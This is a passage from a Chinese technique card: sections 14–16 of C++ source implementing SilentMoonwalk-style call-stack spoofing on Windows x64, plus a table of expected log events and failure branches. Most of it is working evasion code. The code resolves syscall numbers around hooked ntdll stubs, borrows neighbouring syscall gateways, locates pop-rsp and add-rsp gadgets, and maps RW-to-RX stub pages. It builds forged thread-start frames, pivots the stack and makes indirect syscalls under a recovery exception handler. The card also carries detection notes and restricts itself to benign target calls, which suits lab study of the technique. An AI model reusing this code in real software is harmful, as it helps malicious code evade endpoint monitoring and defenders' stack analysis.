`SpoofVeh` 只在 `g_ctx.InWindow != 0` 且尚未恢复过一次异常时介入：它只递增/写入整型字段并从保存的 `SavedRsp` 恢复原栈 `Rsp`、`Rip`（取 `[SavedRsp]` 的 C++ 返回地址）、`Rbp` 与非零失败 `Rax`，随后返回 `EXCEPTION_CONTINUE_EXECUTION`，绝不在异常栈上下文里格式化日志。`MemRegionGuard`/`HandleGuard`/`StackWipe` 保证任何 `CardError` 异常或提前返回都释放私有页、清零合成栈并关闭测试句柄（成功后由调用方解除句柄所有权避免二次关闭）。`mapCodeStubs` 在 64 KiB RW 页内按 `0`、`0x400`、`0x800` 偏移放入三段机器码，刷新指令缓存后统一改为 `PAGE_EXECUTE_READ`（W^X，不保留 RWX 页）。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 14/16 段：VEH 恢复、RAII 守卫与 RW→RX 跳板页装载
LONG CALLBACK SpoofVeh(PEXCEPTION_POINTERS ep) {  // 仅切换窗口内的向量化异常处理器：纯标量操作，不调 API/CRT 格式化
    if (!ep || !ep->ContextRecord || !g_ctx.InWindow) return EXCEPTION_CONTINUE_SEARCH;  // 窗口外异常完全交给默认处理
    if (g_ctx.VehCount != 0) return EXCEPTION_CONTINUE_SEARCH;  // 同一窗口只恢复一次，避免异常循环掩盖崩溃
    uint64_t saved = g_ctx.SavedRsp;  // PivotStub 入口保存的原栈 RSP，其 [saved] 是 C++ call 指令压入的真实返回地址
    if (!saved || (saved & 7) != 0) return EXCEPTION_CONTINUE_SEARCH;  // 尚未写入有效保存值时不做二次野指针解引用
    g_ctx.VehCount = 1; g_ctx.VehCode = ep->ExceptionRecord->ExceptionCode;  // 记录次数与异常码供跳出窗口后读取
    uint64_t retRip = *reinterpret_cast<const uint64_t*>(saved);  // 直接读已保存原栈槽，恢复后等价于执行了一次 ret
    ep->ContextRecord->Rsp = saved + 8;  // 栈指针越过返回地址槽，回到 fn() 调用点之后
    ep->ContextRecord->Rip = retRip;     // 指令指针直接落回 runLive 中 call PivotStub 之后
    ep->ContextRecord->Rbp = g_ctx.SavedRbp;  // 恢复入口 RBP
    ep->ContextRecord->Rax = 0xC0000409ULL;  // 置非零 NTSTATUS（STATUS_STACK_BUFFER_OVERRUN），C++ 侧再以 VehCount 判失败
    return EXCEPTION_CONTINUE_EXECUTION;  // 让系统用改好的 CONTEXT 继续执行（CPU 栈立即回到原 C++ 栈）
}
struct MemRegionGuard {  // VirtualAlloc 私有页守卫：析构可选清零后 MEM_RELEASE
    void* base = nullptr; size_t size = 0; bool wipe = false;
    void freeNow() { if (base) { if (wipe) SecureZeroMemory(base, size); VirtualFree(base, 0, MEM_RELEASE); base = nullptr; } }
    ~MemRegionGuard() { freeNow(); }  // 异常抛出路径自动释放
};
struct HandleGuard {  // 测试事件句柄守卫：ownedHandle 未消费前负责 CloseHandle
    HANDLE h = nullptr;
    ~HandleGuard() { if (h) CloseHandle(h); }  // 若 NtClose 已成功关闭则由 runLive 将 h 置空防双关
};
struct StackWipe {  // 当前线程栈预留区清零守卫：覆盖成功、失败和异常所有返回路径
    uint64_t base = 0, bytes = 0;
    void run() { if (base && bytes) { SecureZeroMemory(reinterpret_cast<void*>(base), static_cast<SIZE_T>(bytes)); base = 0; } }
    ~StackWipe() { run(); }
};
void* allocRwRegion(size_t size, bool wipeOnFree, MemRegionGuard& g) {  // 申请 RW 页并按 Win32 错误码映射退出码
    g.size = size; g.wipe = wipeOnFree; g.base = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!g.base) {
        DWORD e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;  // 拒绝访问归 E_PERM，其余归 E_INTERNAL
        throw CardError(rc, rc == 4 ? "E_PERM" : "E_INTERNAL", "VirtualAlloc failed: " + winErr(e));
    }
    return g.base;
}
struct StubAddrs { uint64_t pivot = 0, exec = 0, restore = 0; };  // 三段桩在 RX 页内的入口地址
StubAddrs mapCodeStubs(const std::string& mode, MemRegionGuard& codePg) {  // RW 写入机器码后改 RX（W^X）
    void* page = allocRwRegion(0x10000, false, codePg);  // 分配 64 KiB 可读写不可执行页
    uint64_t ctxAddr = reinterpret_cast<uint64_t>(&g_ctx);
    std::vector<uint8_t> pv = buildPivotCode(mode, ctxAddr), ex = buildExecCode(ctxAddr), rs = buildRestoreCode(ctxAddr);
    if (pv.size() >= 0x400 || ex.size() >= 0x400 || rs.size() >= 0x400) throw CardError(2, "E_INTERNAL", "stub byte blob too large");
    uint8_t* p = reinterpret_cast<uint8_t*>(page);  // 0/0x400/0x800 三个固定槽位间距 1 KiB，永不重叠
    std::memcpy(p, pv.data(), pv.size()); std::memcpy(p + 0x400, ex.data(), ex.size()); std::memcpy(p + 0x800, rs.data(), rs.size());
    FlushInstructionCache(GetCurrentProcess(), page, 0x10000);  // 确保 CPU 指令缓存看到新写入的机器码
    DWORD oldProt = 0;  // 改为只读可执行页，消除 RWX 同时存在特征并符合缓解策略边界
    if (!VirtualProtect(page, 0x10000, PAGE_EXECUTE_READ, &oldProt)) {
        DWORD e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        throw CardError(rc, rc == 4 ? "E_PERM" : "E_INTERNAL", "VirtualProtect RW->RX failed: " + winErr(e));
    }
    emitLog(1, "INFO", "code.emitted", 0, "stubs emitted: pivot/add/exec/restore bytes=" +
        std::to_string(pv.size() + ex.size() + rs.size()), nullptr, static_cast<long long>(pv.size() + ex.size() + rs.size()));
    emitLog(1, "INFO", "code.protected", 0, "code page protection set to RX (not RWX)");
    StubAddrs sa; uint64_t va = reinterpret_cast<uint64_t>(page);  // 填装入口地址
    sa.pivot = va; sa.exec = va + 0x400; sa.restore = va + 0x800; return sa;
}
```
条件：见卡头前提；进程须允许把私有内存改为 `PAGE_EXECUTE_READ`（ACG 启用时已在第 10 段 `acg.reject` 拦截）。`SpoofVeh` 只在窗口内最多恢复一次，CET `#CP` 若被系统升级为快速失败或 `--alloc-stack` 异常时 RSP 越出 TEB 导致异常派发失败，进程仍可能直接终止。
检测/噪声：`VirtualAlloc`（`MEM_PRIVATE`、`PAGE_READWRITE`）后紧跟 `VirtualProtect` 改为 `PAGE_EXECUTE_READ` 是内存扫描与 ETW-TI/内核内存回调的高价值观测序列（私有可执行页、`PAGE_EXECUTE_READWRITE` 未用但 RW→RX 转换同样可见）；VEH 安装/移除调用若被 ETW-TI 或 EDR 钩取亦可关联到随后的短窗口跳转。

### 15. 正式模式现场切换执行 `runLive`

`runLive` 依次执行「缓解策略预检 → SSN/网关/gadget/伪造帧解析 → 装载 RX 跳板页 → 选合成栈并构建/原位验证链 → 写桥接字或 `g_restoreCtx` → 安装 VEH 并跳转 → 关 VEH、核验 NTSTATUS/返回值、清零合成栈并释放内存」。三种 `--pivot` 在 `syscall` 瞬间都收敛到同一个 `Rip = GateAddr, Rsp = topRsp, Rbp = InitRbp` 状态，因此第 12 段的预校验结果对三种切换方式同样有效；返回后若 `VehCount != 0` 说明窗口内发生过异常并由 VEH 拉回 C++，按失败退出 3。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 15/16 段：正式模式现场切换执行 runLive
void runLive() {  // 只在自有隔离靶场进程内运行；任何预检/验证失败都在跳转前抛错
    queryMitigations(false);  // CET 影子栈/CFG/ACG 命中即记对应 reject 事件并抛 E_VERIFY(3)
    SsnGateInfo sg = resolveSsnAndGate(g_cfg.targetFunc);  // 解析白名单 Nt* 的 SSN 与 ntdll syscall;ret 网关
    GadgetSet gs = findGadgets(g_cfg.pivot != "rtlrestore");  // poprsp/addsp 必须有 .pdata 内 gadget，rtlrestore 可放宽
    std::vector<FrameInfo> frames = resolveFrameList();  // 解析前 depth 个伪造帧模型与已验证返回点
    MemRegionGuard codePg; StubAddrs sa = mapCodeStubs(g_cfg.pivot, codePg);  // 分配 RW→RX 跳板页，异常时 RAII 自动释放
    SecureZeroMemory(&g_ctx, sizeof(g_ctx));  // 清零全局共享块，随后填装参数与地址
    CONTEXT baseCtx; g_pfnCapture(&baseCtx);  // 捕获当前线程真实上下文：用于 refRsp、realSavedRbp 与 rtlrestore 模板
    TargetArgs ta = prepareTargetArgs(); HandleGuard hg; hg.h = ta.ownedHandle;  // 接管测试事件句柄，异常路径由 hg 关闭
    g_ctx.Ssn = sg.ssn; g_ctx.GateAddr = sg.gateAddr; g_ctx.ExecStubAddr = sa.exec;  // 写 SSN 与网关/执行桩地址
    g_ctx.PopRspGadget = gs.popRsp; g_ctx.AddRspGadget = gs.addRsp; g_ctx.RestoreAddr = sa.restore;
    g_ctx.RtlRestoreAddr = reinterpret_cast<uint64_t>(g_pfnRestoreCtx);  // ntdll RtlRestoreContext 函数地址
    g_ctx.RestoreCtxPtr = reinterpret_cast<uint64_t>(&g_restoreCtx);     // 预置 CONTEXT 全局地址
    g_ctx.Mode = g_cfg.pivot == "poprsp" ? 0 : (g_cfg.pivot == "addsp" ? 1 : 2);  // 模式号供诊断核对
    uint64_t chainUpper = 64;  // 估算合成链从 topRsp 向上延伸的最大字节上界（含充足余量）
    for (const FrameInfo& f : frames) chainUpper += f.frameBytes + 32;
    MemRegionGuard allocPg;  // --alloc-stack 的 64 KiB 独立合成栈守卫（析构自动清零并释放）
    uint64_t regionLo = 0, regionHi = 0, topRsp = 0;
    if (g_cfg.allocStack) {  // 自建栈模式：RSP 落在 TEB StackLimit..StackBase 之外，用于正反对照
        allocRwRegion(65536, true, allocPg);  // 分配 64 KiB 私有 RW 页并标记释放前清零
        regionLo = reinterpret_cast<uint64_t>(allocPg.base); regionHi = regionLo + allocPg.size;
        topRsp = ((regionLo + 32768) & ~0xFULL) - 8;  // 页内中部偏上取 %16==8 的 RSP，下方留约 32 KiB 生长空间
        if (!checkStackRange(regionLo, allocPg.size, baseCtx.Rsp, topRsp, false))
            throw CardError(3, "E_VERIFY", "self-allocated stack range rejected");
    } else {  // 默认当前栈预留区模式：所有 RSP 都在 TEB 合法栈范围内
        uint64_t refRsp = baseCtx.Rsp;  // 捕获现场参考 RSP
        if (refRsp < chainUpper + 98304) throw CardError(3, "E_VERIFY", "insufficient stack reference margin");
        topRsp = ((refRsp - 65536 - chainUpper) & ~0xFULL) - 8;  // 距活跃 C++ 栈至少 64 KiB 上方间隔的链底起点
        regionLo = topRsp - 32768; regionHi = topRsp + chainUpper + 1024;  // 预留窗口：下方 32 KiB、上方容整条链
        if (!checkStackRange(regionLo, regionHi - regionLo, refRsp, topRsp, true))
            throw CardError(3, "E_VERIFY", "current thread stack reserve rejected");
    }
    uint64_t initRbp = (regionLo + 4096) & ~0xFULL;  // 合成区内一个 16 字节对齐的非零 RBP 初值
    StackWipe sw;  // 当前线程栈模式在一切退出路径（含异常）都清零合成窗口
    if (!g_cfg.allocStack) { sw.base = regionLo; sw.bytes = regionHi - regionLo; }
    ChainPlan plan = buildSyntheticChain(regionLo, regionHi, topRsp, sg.gateAddr, sa.restore, frames, ta.stackArgs, baseCtx.Rbp, initRbp);
    verifySyntheticChain(plan, regionLo, regionHi, sg.gateAddr, sa.restore, frames, baseCtx);  // 原位真实 RtlVirtualUnwind 复算
    if (plan.maxWrittenEnd > regionHi) rejectChain("chain max written end exceeds reserved region");
    if (g_cfg.pivot == "rtlrestore") {  // 预置 CONTEXT_FULL：RtlRestoreContext 一次性装载 Rip/Rsp/Rbp 进入执行桩
        g_restoreCtx = baseCtx; g_restoreCtx.Rip = sa.exec; g_restoreCtx.Rsp = topRsp;
        g_restoreCtx.Rbp = plan.initRbp; g_restoreCtx.ContextFlags = CONTEXT_FULL;
    } else {  // poprsp/addsp 桥接字全部写在 topRsp 下方，与上方链槽互不重叠
        uint64_t synthBase = (g_cfg.pivot == "poprsp") ? (topRsp - 8) : (topRsp - 16 - gs.addImm);
        if (synthBase < regionLo || (synthBase & 0xF) != 0) rejectChain("bridge synthBase alignment or bounds invalid");
        g_ctx.PivotArg = synthBase;  // PivotStub 把 synthBase 存到原栈顶，供 pop rsp 弹入 RSP
        if (g_cfg.pivot == "poprsp") writeQ(synthBase, sa.exec);  // pop rsp 落 synthBase 后，ret 弹 [synthBase]=execAddr
        else { writeQ(synthBase, gs.addRsp); writeQ(synthBase + 8 + gs.addImm, sa.exec); }  // ret 先进 add rsp,X;ret 再弹 execAddr
    }
    void* veh = AddVectoredExceptionHandler(1, &SpoofVeh);  // 首优先级 VEH；返回 NULL 说明安装失败
    if (!veh) throw CardError(2, "E_INTERNAL", "AddVectoredExceptionHandler failed");
    emitLog(1, "INFO", "veh.install", 0, "VEH installed for switch window");
    emitLog(1, "INFO", "spoof.begin", 0, "entering switch window: pivot=" + g_cfg.pivot +
        " alloc_stack=" + (g_cfg.allocStack ? "1" : "0") + " depth=" + std::to_string(frames.size()));
    uint64_t rawStatus = 0;  // 承接 RAX 中的 NTSTATUS 返回码
    try {  // 切换窗口：InWindow 开启期间真实执行合成栈路径
        g_ctx.InWindow = 1;
        rawStatus = reinterpret_cast<FnPivotEntry>(sa.pivot)();  // call 进入 PivotStub；最终经 RestoreStub 的 ret 回到本行
        g_ctx.InWindow = 0;  // 已回到原 C++ 栈与 RBP，立即关闭异常恢复窗口
    } catch (...) {
        g_ctx.InWindow = 0; RemoveVectoredExceptionHandler(veh); throw;  // C++ 异常兜底撤除 VEH 后重抛
    }
    RemoveVectoredExceptionHandler(veh);  // 窗口结束立刻移除 VEH，避免影响后续其他异常
    if (g_ctx.VehCount != 0) {  // VEH 在窗口内捕获过异常并拉回 C++：统一映射为退出 3 E_VERIFY
        emitLog(2, "WARN", "veh.exception", 3, "exception inside switch window code=" + fmtHex(g_ctx.VehCode));
        emitLog(2, "WARN", "veh.restore", 3, "VEH restored original RSP/RBP and resumed at C++ caller");
        throw CardError(3, "E_VERIFY", "VEH recovered exception during spoof window");
    }
    uint32_t st = static_cast<uint32_t>(rawStatus);  // 取低 32 位 NTSTATUS 判断成功/权限/一般失败
    if (st == 0xC0000022U) throw CardError(4, "E_PERM", "target syscall returned STATUS_ACCESS_DENIED");
    if (static_cast<int32_t>(st) < 0) throw CardError(3, "E_VERIFY", "target syscall returned failure NTSTATUS=" + fmtHex(st));
    if (g_cfg.targetFunc == "NtClose") hg.h = nullptr;  // NtClose 成功关闭测试句柄，解除 HandleGuard 所有权防二次关闭
    else {  // NtQueryInformationProcess 成功还需核对返回长度与 PEB 指针，证明栈参数与寄存器参数都传对
        ProcBasicInfo pbi{}; std::memcpy(&pbi, &g_ctx.InfoBuf[0], sizeof(pbi));
        if (g_ctx.RetLen < sizeof(ProcBasicInfo) || pbi.PebBaseAddress == 0)
            throw CardError(3, "E_VERIFY", "PBI output validation failed");
    }
    sw.run(); if (allocPg.base) allocPg.freeNow();  // 清零并释放合成栈区（当前栈模式 sw.run 已清零）
    emitLog(1, "INFO", "stack.zeroed", 0, "synthetic stack window zeroed", nullptr,
        static_cast<long long>(g_cfg.allocStack ? 65536 : (regionHi - regionLo)));
    emitLog(1, "INFO", "spoof.done", 0, g_cfg.targetFunc + " ok status=" + fmtHex(st) + " veh_count=0");
    codePg.freeNow();  // 释放 RW→RX 跳板私有页
    emitLog(1, "INFO", "cleanup.done", 0, "VEH removed, stack zeroed, code and stack regions released");
}
```
条件：见卡头前提；正式模式必须在未启用 CET Shadow Stack/CFG/ACG 的自有隔离靶场进程内运行，且 `chain.verified` 必须先于 `spoof.begin` 出现；`--alloc-stack` 下若内核/异常派发因 `RSP` 在 TEB 栈界外而拒绝或失败，进程可能直接异常终止（属预期观测分支）。
检测/噪声：窗口内对 EDR 的栈采样/ETW StackWalk/ETW-TI 栈回溯会呈现 `ntdll` 网关 → 私有匿名页地址（或采样瞬间）及随后的 `BaseThreadInitThunk`/`RtlUserThreadStart` 伪造帧链（采样落在伪造窗口内时）；内核 syscall 回调与 ETW-TI 看到的系统调用参数、线程起始地址不因子伪造而改变，返回后栈被 `SecureZeroMemory` 清零。

### 16. 只读自检 `runSelftest`、匿名命名空间收尾与全局 `main`

`runSelftest` 完成配置合并后的全部只读素材解析（缓解策略只读记录、SSN/网关、gadget、`.pdata` 帧模型与返回点），在堆上 `std::vector` 缓冲里调用同一个 `buildSyntheticChain`/`verifySyntheticChain` 验证合成链与真实 `RtlVirtualUnwind` 一致；随后跑两组预期失败的 `stack.reject` 负向边界测试，并在内存中核对三段机器码的精确长度与末尾跳转/返回字节。全程不分配可执行页、不写当前线程合成栈、不安装 VEH、不切换 `RSP`、不创建测试事件也不发起目标 `Nt*` 调用。`main` 放在全局命名空间，统一解析 ntdll `Rtl*` 导出、拦截 WOW64，并把 `CardError`/其他异常映射为 D02 退出码与 `fatal` 日志。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 16/16 段：只读自检、命名空间收尾与全局 main
void runSelftest() {  // 只读自检：验证素材解析、模型与 OS 展开一致性、边界拒绝逻辑与字节编码
    emitLog(1, "INFO", "selftest.begin", 0, "read-only selftest started");
    queryMitigations(true);  // 只记录进程缓解策略，不拒绝（验证策略查询代码路径本身可用）
    SsnGateInfo sg = resolveSsnAndGate(g_cfg.targetFunc);  // 只读解析 SSN 与网关地址，不执行 syscall
    (void)findGadgets(true);  // 确认 .pdata 覆盖区内的桥接 gadget 在当前系统版本存在（rtlrestore 亦顺带验证）
    std::vector<FrameInfo> frames = resolveFrameList();  // 解析伪造帧 .pdata 模型并用真实展开器探针核对
    g_ctx.RetLen = 0; std::vector<uint64_t> stackArgs;  // 只准备栈参数数值向量，不创建事件句柄
    if (g_cfg.targetFunc == "NtQueryInformationProcess")
        stackArgs.push_back(reinterpret_cast<uint64_t>(&g_ctx.RetLen));  // 仅把指针数值写入测试缓冲，不传给内核
    std::vector<uint8_t> buf(65536, 0);  // 64 KiB 堆测试缓冲，替代真实线程栈或私有合成栈
    uint64_t regionLo = reinterpret_cast<uint64_t>(buf.data()), regionHi = regionLo + buf.size();
    uint64_t topRsp = ((regionLo + 16384) & ~0xFULL) - 8;  // %16==8 的合成栈顶位置（只作展开算术坐标）
    uint64_t initRbp = (regionLo + 1024) & ~0xFULL;  // 非零对齐初始 RBP
    uint64_t restoreLeaf = 0x0000010000000000ULL;  // 规范地址空间内的假定叶桩地址（无 .pdata，绝不跳转执行）
    CONTEXT baseCtx; g_pfnCapture(&baseCtx);  // 用户态寄存器捕获，不产生系统调用
    ChainPlan plan = buildSyntheticChain(regionLo, regionHi, topRsp, sg.gateAddr, restoreLeaf,
        frames, stackArgs, baseCtx.Rbp, initRbp);  // 在堆缓冲上完整构建链
    verifySyntheticChain(plan, regionLo, regionHi, sg.gateAddr, restoreLeaf, frames, baseCtx);  // 用真实 OS 展开逐步复算
    SecureZeroMemory(buf.data(), buf.size());  // 清除测试缓冲中的伪造槽位
    uint64_t dummyRef = reinterpret_cast<uint64_t>(&buf[0]) + 8192;  // 仅供函数签名占位，两组测试都应提前失败
    bool neg1 = checkStackRange(0x1000ULL, 0x2000ULL, 0x100000ULL, 0x1800ULL, true);  // 低未映射地址：必拒绝
    bool neg2 = checkStackRange(regionLo + 4096, 0x2000ULL, dummyRef, regionLo + 8192, true);  // 堆地址在 TEB 栈外：必拒绝
    if (neg1 || neg2) throw CardError(3, "E_VERIFY", "negative stack boundary test failed to reject");
    uint64_t ca = reinterpret_cast<uint64_t>(&g_ctx);  // 生成四份机器码向量做纯内存编码核对
    std::vector<uint8_t> pv = buildPivotCode("poprsp", ca), pvR = buildPivotCode("rtlrestore", ca);
    std::vector<uint8_t> ex = buildExecCode(ca), rs = buildRestoreCode(ca);
    if (pv.size() != 48 || pvR.size() != 42 || ex.size() != 65 || rs.size() != 25 ||
        pv[pv.size() - 2] != 0xFF || pv.back() != 0xE0 || pvR[pvR.size() - 2] != 0xFF || pvR.back() != 0xE0 ||
        ex[ex.size() - 3] != 0x41 || ex[ex.size() - 2] != 0xFF || ex.back() != 0xE3 || rs.back() != 0xC3)
        throw CardError(2, "E_INTERNAL", "byte emitter self-check failed");
    emitLog(1, "INFO", "code.emitted", 0, "selftest byte encodings verified in memory (not mapped RX)", nullptr,
        static_cast<long long>(pv.size() + pvR.size() + ex.size() + rs.size()));
    emitLog(1, "INFO", "selftest.ok", 0, "selftest passed: no exec page, no RSP switch, no target syscall; 2 stack.reject expected");
    std::printf("selftest ok: target=%s depth=%d pivot=%s\n", g_cfg.targetFunc.c_str(), g_cfg.depth, g_cfg.pivot.c_str());
    std::fflush(stdout);
}
}  // namespace（全局 main 必须定义在命名空间之外）

int main(int argc, char** argv) {  // 程序入口：帮助预扫、平台/导出准备、配置加载与统一异常/退出码映射
    for (int i = 1; i < argc; ++i) if (std::strcmp(argv[i], "--help") == 0) {  // --help 不读配置、不写日志，直接返回 0
        std::printf("Usage: smwframe.exe [--config FILE] [--log-level LEVEL] [--target-function NAME]\n"
            "                     [--fake-funcs mod.dll!A,mod.dll!B] [--depth N]\n"
            "                     [--pivot poprsp|addsp|rtlrestore] [--alloc-stack] [--selftest]\n");
        return 0;
    }
    try {
        BOOL wow64 = FALSE;  // 拒绝 WOW64：x86 兼容层使用不同的栈与 unwind 机制
        if (!IsWow64Process(GetCurrentProcess(), &wow64) || wow64)
            throw CardError(3, "E_VERIFY", "WOW64 process detected; native AMD64 process required");
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");  // ntdll 在所有 Windows 进程启动时即已映射
        if (!ntdll) throw CardError(2, "E_INTERNAL", "ntdll module handle unavailable");
        g_pfnLookup = reinterpret_cast<FnLookup>(GetProcAddress(ntdll, "RtlLookupFunctionEntry"));
        g_pfnUnwind = reinterpret_cast<FnUnwind>(GetProcAddress(ntdll, "RtlVirtualUnwind"));
        g_pfnCapture = reinterpret_cast<FnCapture>(GetProcAddress(ntdll, "RtlCaptureContext"));
        g_pfnRestoreCtx = reinterpret_cast<FnRestoreContext>(GetProcAddress(ntdll, "RtlRestoreContext"));
        if (!g_pfnLookup || !g_pfnUnwind || !g_pfnCapture || !g_pfnRestoreCtx)  // 导出缺失属内部环境失败，退出 2
            throw CardError(2, "E_INTERNAL", "required ntdll Rtl* export resolution failed");
        loadConfig(argc, argv);  // 四层配置合并与校验（内部完成类型/范围/白名单/日志级别判定）
        if (g_cfg.help) return 0;  // loadConfig 若因 help 提前返回则直接成功退出
        if (g_cfg.selftest) { runSelftest(); return 0; }  // 自检路径绝不进入 runLive
        runLive(); return 0;  // 正式路径成功完成目标调用、恢复栈与清理后返回 E_OK
    } catch (const CardError& e) {
        emitLog(3, "ERROR", "fatal", e.code, e.detail, e.shortCode); return e.code;  // 受控失败：输出短码并返回约定退出码
    } catch (const std::exception& e) {
        emitLog(3, "ERROR", "fatal", 2, e.what(), "E_INTERNAL"); return 2;  // STL/其他标准异常归内部错误 E_INTERNAL
    } catch (...) {
        emitLog(3, "ERROR", "fatal", 2, "unknown non-standard exception", "E_INTERNAL"); return 2;  // 未知异常兜底退出 2
    }
}
```
条件：见卡头前提；`main` 在调用 `loadConfig` 前完成非 WOW64 检查与 `ntdll` 四个 `Rtl*` 导出解析；`runSelftest` 中出现的两条 `stack.reject` WARN 是预期负向测试日志，随后必须出现 `chain.verified` 与 `selftest.ok` 且退出码为 0。
检测/噪声：自检路径只读访问自身进程 `ntdll`/系统模块与可选配置文件，唯一的文件写入是调用方重定向的 `stderr` 日志文件；自检不分配可执行内存、不改 `VirtualProtect`、不切栈、不执行目标系统调用，因此不会触发栈伪造或间接 syscall 的行为告警。

## 预期行为与失败分支

以下按本卡代码实际分支整理（证据状态 `文档核对`，未在 Windows 实机执行；首次在隔离靶场验证时应以实机退出码与 `stderr` JSON Lines 核对本表）。正式模式正常路径的事件时间顺序与 `runLive` 调用顺序一致：`config.loaded` → `mitigation.checked` →（解析 SSN 时首次建 ntdll 视图）`pdata.parsed` →（可选 `ssn.neighbor`）`gate.located`（或 `gate.borrow`）→ `ssn.resolved` →（扫描 gadget 模块时按需出现 `pdata.parsed` 与）`gadget.located` →（解析伪造帧模块未缓存时的 `pdata.parsed` 与）`frame.resolved` → `code.emitted` → `code.protected` → `stack.bounds` → `chain.built` → `chain.verified` → `veh.install` → `spoof.begin` → `stack.zeroed` → `spoof.done` → `cleanup.done`（同一模块的 `pdata.parsed` 因视图缓存只输出一次）。所有非 0 退出路径在 `main` 统一追加一条 `event="fatal"`、`level="ERROR"`、`rc=<退出码>`、`err="<E_* 短码>"` 日志（进程崩溃类分支除外）。

| 场景 / 触发条件 | 关键日志事件与输出 | 退出码 / 短码 | 行为与现场状态说明 |
| --- | --- | --- | --- |
| `--help`（任意位置出现） | `stdout` 打印 Usage 三行；无 `stderr` 日志 | 0 / `E_OK` | 预扫 `argv` 直接返回，不读配置文件、不查系统缓解策略、不分配页 |
| `--selftest` 正常通过 | `selftest.begin`、`pdata.parsed`、`frame.resolved`、`gadget.located`、`ssn.resolved`、`chain.built`、`chain.verified`，随后恰好两条负向 `stack.reject` WARN，最后 `code.emitted`、`selftest.ok`；`stdout` 末行以 `selftest ok` 开头 | 0 / `E_OK` | 全程不分配可执行页、不改 `VirtualProtect`、不写当前线程合成栈、不装 VEH、不切 `RSP`、不发目标 `Nt*` 调用；链在堆 `std::vector` 内用真实 `RtlVirtualUnwind` 复算一致 |
| 正式模式 `--pivot poprsp`（默认） | `stack.bounds`、`chain.built`、`chain.verified` 先于 `spoof.begin` 出现；随后 `stack.zeroed`、`spoof.done`（`veh_count=0`）、`cleanup.done` | 0 / `E_OK` | 经 `.pdata` 覆盖区 `pop rsp; ret` 切到 `synthBase`，桥接弹入 `ExecSyscallStub` 后 `RSP = topRsp`；`NtQueryInformationProcess` 返回 `0` 且 `RetLen >= 48`、`PebBaseAddress != 0`（或 `NtClose` 返回 `0`）后由 `RestoreStub` 恢复原 `RSP`/`RBP` 并清零合成栈 |
| 正式模式 `--pivot addsp` | 同上，另含 `gadget.located`（`kind=add_rsp imm=...`） | 0 / `E_OK` | `pop rsp` 后 `ret` 先进 `.pdata` 内 `add rsp, X; ret`（`X % 16 == 8`），跳过桥接填充后 `ret` 进 `ExecSyscallStub`，`RSP = synthBase + 16 + X = topRsp`；链布局与预校验与默认模式完全相同 |
| 正式模式 `--pivot rtlrestore` | 同上，不要求 gadget（缺失时 `gadget.located` WARN 容忍） | 0 / `E_OK` | `PivotStub` 保存 `SavedRsp/SavedRbp` 后尾跳 `ntdll!RtlRestoreContext(&g_restoreCtx, NULL)` 恢复预置 `CONTEXT_FULL` 到 `ExecSyscallStub`，CPU `RSP = topRsp`；返回仍走叶子 `RestoreStub` |
| `--alloc-stack` 且窗口内正常完成 | 同上，`stack.bounds` 含 `teb_checked=0 alloc_mode=1` | 0 / `E_OK`（若窗口内正常返回） | `RSP` 位于 64 KiB `VirtualAlloc` 私有页而非 TEB `StackLimit..StackBase` 内：成功返回则正常恢复；若内核栈回溯截断或异常派发失败则可能观察到回溯不完整、栈参数读取异常或进程崩溃（见下方崩溃分支） |
| CET 用户影子栈启用（或策略查询失败不可知） | `mitigation.checked`（`cet=1` 或 `cet_known=0`）→ `cet.reject` → `fatal` | 3 / `E_VERIFY` | 在分配跳板页之前拒绝；不尝试 `ret` 伪造，避免触发硬件 `#CP`；可用 `--selftest` 查看策略状态 |
| CFG 或 ACG 启用 | `mitigation.checked` → `cfg.reject` 或 `acg.reject` → `fatal` | 3 / `E_VERIFY` | CFG 保守拒绝间接跳往函数体中部 gadget；ACG 禁止动态代码转可执行，均在跳板页分配前退出 |
| WOW64 进程、非 AMD64 映像 | `fatal`（`WOW64 process detected`）或 `frame.reject`（`arch mismatch`） | 3 / `E_VERIFY` | `IsWow64Process` 与 `IMAGE_FILE_MACHINE_AMD64`/`Magic 0x20B` 双重把关；源码另有 `_M_X64` 编译宏断言 |
| `.pdata` 缺失、`Size % 12 != 0`、RVA 越出 `SizeOfImage` | `frame.reject`（`exception dir...`）→ `fatal` | 3 / `E_VERIFY` | 不采用上游 `size/12` 静默截断尾项做法，直接拒绝整模块视图 |
| `UNWIND_INFO` `Version` 非 1/2、`CHAININFO`、`SET_FPREG`、`EPILOG`、RBP `SAVE_NONVOL`、未知 opcode、帧 >16 KiB | `frame.reject`（`unwind model reject: ... reason=...`）→ `fatal` | 3 / `E_VERIFY` | 在解析 `<FAKE_FRAME_FUNCS>` 对应函数时拒绝；不跳过不支持 opcode 凑帧大小 |
| 导出函数无 `.pdata`（叶函数/转发器）或函数体无探针一致的 `call` 返回点 | `frame.reject`（`leaf or forwarder` 或 `no verified body return point`）→ `fatal` | 3 / `E_VERIFY` | 明确伪造帧返回点必须被 `RUNTIME_FUNCTION` 覆盖且 `RtlVirtualUnwind` 结果与模型逐项相等 |
| `Nt*` 入口被钩且邻居 SSN 投票 <2 票（或间距异常、距离 >±256 桩） | `ssn.neighbor` WARN → `fatal` | 3 / `E_VERIFY` | 失败关闭，不回退 Win32 API 也不使用 `SSN=0` 猜测值 |
| 目标桩内 `0F 05 C3` 被破坏但邻居有干净网关 | `gate.borrow` WARN（`rc=3` 仅作严重度提示，进程可继续）→ `ssn.resolved`（`borrowed_gate=1`）→ `chain.verified` → 正常运行流程 | 0 / `E_OK`（若后续调用成功） | 借用邻居 `syscall; ret` 网关使合成栈预校验仍可通过，但 `syscall` RIP 所在邻居桩的 `mov eax` SSN 与执行时 `eax`（目标 SSN）不一致，暴露比默认模式更强的间接 syscall 判据 |
| `poprsp`/`addsp` 找不到合规 `pop rsp`/`add rsp,X` gadget | `gadget.located` WARN → `fatal` | 3 / `E_VERIFY` | 扫描严格限于 `.pdata` 覆盖且页可执行的字节序列，不用数据段或私有页 gadget 凑数 |
